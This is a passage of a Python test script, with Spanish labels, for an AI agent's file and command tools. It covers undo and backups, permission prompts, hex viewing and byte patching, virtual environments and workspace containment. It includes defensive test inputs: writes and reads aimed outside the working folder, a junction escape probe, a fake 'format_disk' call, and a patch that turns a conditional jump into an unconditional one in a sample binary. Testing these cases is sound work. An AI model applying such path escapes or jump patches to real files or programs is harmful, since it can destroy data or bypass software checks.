check("caso real: deshacer devuelve el exe original byte a byte", sha(os.path.join(ws, "dist", "app.exe")) == h_exe and tb_o.journal == [], msg)

mk(os.path.join(ws, "salida.txt"), b"lo de antes\n")
r = tb_o.execute("run_command", {"command": "echo nuevo> salida.txt"})
check("redirección >: pisa, y queda la copia", open(os.path.join(ws, "salida.txt"), "rb").read().startswith(b"nuevo") and len(tb_o.journal) == 1, r)
tb_o.undo_last()
check("redirección >: deshacer la restaura", open(os.path.join(ws, "salida.txt"), "rb").read() == b"lo de antes\n")
r = tb_o.execute("run_command", {"command": "powershell -NoProfile -Command \"Copy-Item a.bin -Destination salida.txt -Force\""})
check("PowerShell Copy-Item: pisa, y queda la copia", open(os.path.join(ws, "salida.txt"), "rb").read() == b"AAA" and len(tb_o.journal) == 1, r)
tb_o.undo_last()
check("PowerShell Copy-Item: deshacer la restaura", open(os.path.join(ws, "salida.txt"), "rb").read() == b"lo de antes\n")

n_bk = len(os.listdir(bk_o))
r = tb_o.execute("run_command", {"command": "copy no_existe.bin salida.txt"})
check("CONTROL: si el comando falla y no toca el destino, no queda entrada en el diario ni copia suelta",
      tb_o.journal == [] and len(os.listdir(bk_o)) == n_bk and "kept a copy" not in r, (r, os.listdir(bk_o)))
# dos copias del mismo archivo en el mismo segundo y con el mismo largo de diario (deshacer y volver a cambiar):
# antes la segunda pisaba a la primera. Se fija la hora para que la colisión no dependa de la suerte.
_real_strftime = at.time.strftime
at.time.strftime = lambda fmt, *a: "20260101-000000" if fmt == "%Y%m%d-%H%M%S" else _real_strftime(fmt, *a)
try:
    mk(os.path.join(ws, "salida.txt"), b"VERSION 1\n")
    c1 = tb_o._backup(os.path.join(ws, "salida.txt"))
    mk(os.path.join(ws, "salida.txt"), b"VERSION 2\n")
    c2 = tb_o._backup(os.path.join(ws, "salida.txt"))
    s1 = tb_o._save_before_undo(os.path.join(ws, "salida.txt"))
    s2 = tb_o._save_before_undo(os.path.join(ws, "salida.txt"))
finally:
    at.time.strftime = _real_strftime
check("copias en el mismo segundo: nombres distintos", len({c1, c2}) == 2 and len({s1, s2}) == 2, (c1, c2, s1, s2))
check("CONTROL: la primera copia sobrevive intacta a la segunda", open(c1, "rb").read() == b"VERSION 1\n"
      and open(c2, "rb").read() == b"VERSION 2\n", (c1, c2))
for x in (c1, c2, s1, s2):
    os.remove(x)
mk(os.path.join(ws, "salida.txt"), b"lo de antes\n")
check("CONTROL: un destino fuera de la carpeta no se respalda desde acá",
      tb_o._overwritable("copy calc.py ..\\afuera\\secreto.txt") == [])
check("CONTROL: un comando sin destinos no genera copias", tb_o.execute("run_command", {"command": "echo hola"}) and tb_o.journal == [])

pedidos.clear()
tb_p = at.ToolBox(ws, confirm=confirm_no, approval="ask", backup_dir=bk_o)
n_bk = len(os.listdir(bk_o))
r = tb_p.execute("run_command", {"command": "copy /b a.bin + b.bin dist\\app.exe"})
check("con aprobación 'ask', el pedido de permiso dice qué archivo se pisa", "Sobrescribe" in pedidos[0][2] and "dist/app.exe" in pedidos[0][2], pedidos)
check("denegado: no se ejecuta ni se hace copia", r.startswith("DENIED") and sha(os.path.join(ws, "dist", "app.exe")) == h_exe
      and len(os.listdir(bk_o)) == n_bk, r)
for f in ("a.bin", "b.bin", "salida.txt"):
    os.remove(os.path.join(ws, f))

# ---- binarios: ver, buscar y modificar bytes (como un editor hexadecimal)
prog = os.path.join(ws, "prog.bin")
mk(prog, b"MZ\x90\x00" + b"\x00" * 60 + b"\x74\x05\x90\x90" + "Hola".encode("utf-16-le") + b"fin")
h_prog, n_prog = sha(prog), os.path.getsize(prog)
r = ex("hex_dump", {"path": "prog.bin", "offset": "0x40", "length": 4})
check("hex_dump muestra los bytes pedidos", "00000040  74 05 90 90" in r, r)
check("hex_dump no lee fuera de la carpeta", ex("hex_dump", {"path": os.path.join(outside, "secreto.txt")}).startswith("ERROR"))
check("hex_dump: desplazamiento pasado el final es error claro", ex("hex_dump", {"path": "prog.bin", "offset": 9999}).startswith("ERROR"))
check("hex_dump acepta un hexa sin prefijo si lleva letras ('4A' -> 0x4A)",
      "0000004A" in ex("hex_dump", {"path": "prog.bin", "offset": "4A", "length": 2}),
      ex("hex_dump", {"path": "prog.bin", "offset": "4A", "length": 2})[:40])
check("hex_dump: '40' sin letras sigue siendo decimal (byte 40 = 0x28), no 0x40",
      ex("hex_dump", {"path": "prog.bin", "offset": "40", "length": 4}).startswith("[prog.bin: bytes 0x28"),
      ex("hex_dump", {"path": "prog.bin", "offset": "40", "length": 4})[:40])
check("hex_dump: un offset que no es número da el error con los tres formatos",
      "use 60, 0x3C or 3C" in ex("hex_dump", {"path": "prog.bin", "offset": "xyz"}),
      ex("hex_dump", {"path": "prog.bin", "offset": "xyz"}))
r = ex("find_bytes", {"path": "prog.bin", "pattern": "74 05"})
check("find_bytes encuentra bytes en hex", "0x00000040" in r and "1 match" in r, r)
r = ex("find_bytes", {"path": "prog.bin", "pattern": "Hola", "text": True})
check("find_bytes encuentra texto en UTF-16", "0x00000044" in r and "utf-16le" in r, r)
pedidos.clear()
r = ex("patch_bytes", {"path": "prog.bin", "offset": "0x40", "expect": "75 05", "new": "EB 05"})
check("patch_bytes con 'expect' equivocado no escribe ni pregunta", r.startswith("ERROR") and sha(prog) == h_prog and not pedidos, r)
r = ex("patch_bytes", {"path": "prog.bin", "offset": "0x40", "expect": "74 05", "new": "EB"})
check("patch_bytes con largos distintos es error", r.startswith("ERROR") and sha(prog) == h_prog, r)
r = at.ToolBox(ws, confirm=confirm_no, approval="ask", backup_dir=bk).execute(
    "patch_bytes", {"path": "prog.bin", "offset": "0x40", "expect": "74 05", "new": "EB 05"})
check("patch_bytes denegado no escribe", r.startswith("DENIED") and sha(prog) == h_prog, r)
pedidos.clear()
r = ex("patch_bytes", {"path": "prog.bin", "offset": "0x40", "expect": "74 05", "new": "EB 05"})
with open(prog, "rb") as f:
    datos = f.read()
check("patch_bytes escribe, verifica y no cambia el tamaño", r.startswith("OK") and datos[0x40:0x42] == b"\xEB\x05"
      and len(datos) == n_prog and datos[:0x40] == b"MZ\x90\x00" + b"\x00" * 60, r)
check("patch_bytes pide permiso como edición, con antes y después", pedidos and pedidos[0][0] == "edit"
      and "-00000040  74 05" in pedidos[0][2] and "+00000040  EB 05" in pedidos[0][2], pedidos)
tb.undo_last()
check("deshacer restaura el binario byte por byte", sha(prog) == h_prog)
os.remove(prog)

# ---- programas de análisis: dumpbin se encuentra aunque no esté en el PATH, y corre
if at.msvc_bin_dir():
    r = ex("run_command", {"command": "dumpbin /headers " + sys.executable})
    check("dumpbin corre desde run_command sin estar en el PATH", r.startswith("[exit code 0]") and "PE signature found" in r, r[:300])
else:
    print("AVISO no se probó dumpbin: no hay Visual Studio con herramientas de C++ en esta PC")
r = ex("external_tools", {})
check("external_tools informa dumpbin y las librerías de Python", "dumpbin:" in r and "pefile=" in r, r)

# ---- entorno virtual: cada comando lo usa sin activarlo
ws_v = os.path.join(base, "con_venv")
os.makedirs(ws_v)
tb_v = at.ToolBox(ws_v, confirm=confirm_si, approval="ask", backup_dir=os.path.join(base, "respaldos_v"))
r0 = tb_v.execute("run_command", {"command": 'python -c "import sys; print(sys.prefix)"'})
check("control: sin .venv, Python es el del sistema", ws_v.lower() not in r0.lower(), r0)
r = tb_v.execute("run_command", {"command": "python -m venv --without-pip .venv", "timeout": 120})
check("(preparación) .venv creado", r.startswith("[exit code 0]") and tb_v.venv_dir(), r)
r = tb_v.execute("run_command", {"command": 'python -c "import sys; print(sys.prefix)"'})
cfg_v = os.path.join(ws_v, ".venv", "pyvenv.cfg")
_cfg = open(cfg_v, encoding="utf-8").read()
open(cfg_v, "w", encoding="utf-8").write("home = Z:\\no-existe\n")
check("un .venv traído de otra PC (su Python no está) se ignora", tb_v.venv_dir() is None)
open(cfg_v, "w", encoding="utf-8").write(_cfg)
check("con .venv, cada comando usa su Python sin activarlo", os.path.join(ws_v, ".venv").lower() in r.lower(), r)

# ---- protocolo
check("herramienta desconocida: error que lista las válidas", "unknown tool" in ex("format_disk", {}) and "read_file" in ex("format_disk", {}))
check("argumentos de más: error claro, no excepción", ex("read_file", {"path": "calc.py", "basura": 1}).startswith("ERROR"))
check("falta un argumento obligatorio: error claro", ex("read_file", {}).startswith("ERROR"))
check("parse_args tolera vacío", at.parse_args("") == {} and at.parse_args(None) == {})
try:
    at.parse_args('{"path": "a"')
    check("parse_args con JSON cortado lanza ToolError", False)
except at.ToolError:
    check("parse_args con JSON cortado lanza ToolError", True)
check("hay una spec por cada herramienta implementada", {s["function"]["name"] for s in at.SPECS} == {n[5:] for n in dir(tb) if n.startswith("tool_")})

# ---- los controles sobrevivieron a todo
for p, h0 in control.items():
    check(f"CONTROL intacto: {os.path.relpath(p, base)}", os.path.exists(p) and sha(p) == h0)
check("nada apareció fuera de la carpeta de trabajo", sorted(os.listdir(outside)) == ["secreto.txt"], os.listdir(outside))

print("\nFALLAS:", fallas if fallas else "ninguna")
subprocess.run(["cmd", "/c", "rmdir", os.path.join(ws, "sub", "puerta")], capture_output=True)   # quita el junction sin seguirlo
sys.exit(1 if fallas else 0)
